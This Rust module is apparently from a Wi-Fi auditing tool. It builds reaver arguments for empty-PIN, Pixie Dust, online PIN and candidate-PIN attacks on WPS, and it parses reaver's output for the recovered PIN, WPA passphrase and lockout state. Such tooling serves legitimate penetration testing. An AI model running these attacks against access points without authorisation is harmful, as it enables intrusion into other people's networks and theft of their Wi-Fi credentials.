//! reaver wrapper: build argv and scrape the result.

use crate::tools::cap;
use crate::wps::{Method, Outcome, WpsConfig};

/// Base argv shared by every reaver invocation: interface, BSSID, verbosity
/// and (when known) the locked channel.
fn base_argv(cfg: &WpsConfig) -> Vec<String> {
    let mut a = vec![
        "-i".into(),
        cfg.iface.clone(),
        "-b".into(),
        cfg.bssid.clone(),
        "-vv".into(),
    ];
    if let Some(ch) = cfg.channel {
        a.push("-c".into());
        a.push(ch.to_string());
    }
    a
}

/// Build reaver argv for one method.
pub fn argv(cfg: &WpsConfig, method: Method) -> Vec<String> {
    let mut a = base_argv(cfg);
    match method {
        Method::EmptyPin => {
            a.push("-p".into());
            a.push(String::new());
            a.push("-g".into());
            a.push("1".into());
        }
        Method::Pixie => a.push("-K".into()),
        Method::CandidatePin => {} // handled by argv_candidate
        Method::OnlinePin => {
            if let Some(pin) = &cfg.pin {
                a.push("-p".into());
                a.push(pin.clone());
            }
        }
    }
    a
}

/// Build reaver argv for a single-attempt candidate PIN test.
/// Uses `-g 1` (one attempt), `-l` (lock-detect), `-r 60` (60s lock wait).
pub fn argv_candidate(cfg: &WpsConfig, pin: &str) -> Vec<String> {
    let mut a = base_argv(cfg);
    a.push("-p".into());
    a.push(pin.to_string());
    a.push("-g".into());
    a.push("1".into());
    a.push("-l".into());
    a.push("-r".into());
    a.push("60".into());
    a
}

/// Scrape reaver's output for the PIN, PSK, SSID and lock state.
pub fn parse(output: &str) -> Outcome {
    let pin = cap(output, r"WPS PIN: '([0-9]+)'");
    let psk = cap(output, r"WPA PSK: '([^']*)'");
    let essid = cap(output, r"AP SSID: '([^']*)'");
    let locked = output.contains("rate limiting")
        || output.contains("AP is locked")
        || output.contains("ap_setup_locked");
    let success = pin.is_some();
    Outcome {
        essid,
        pin,
        psk,
        locked,
        success,
        ..Default::default()
    }
}
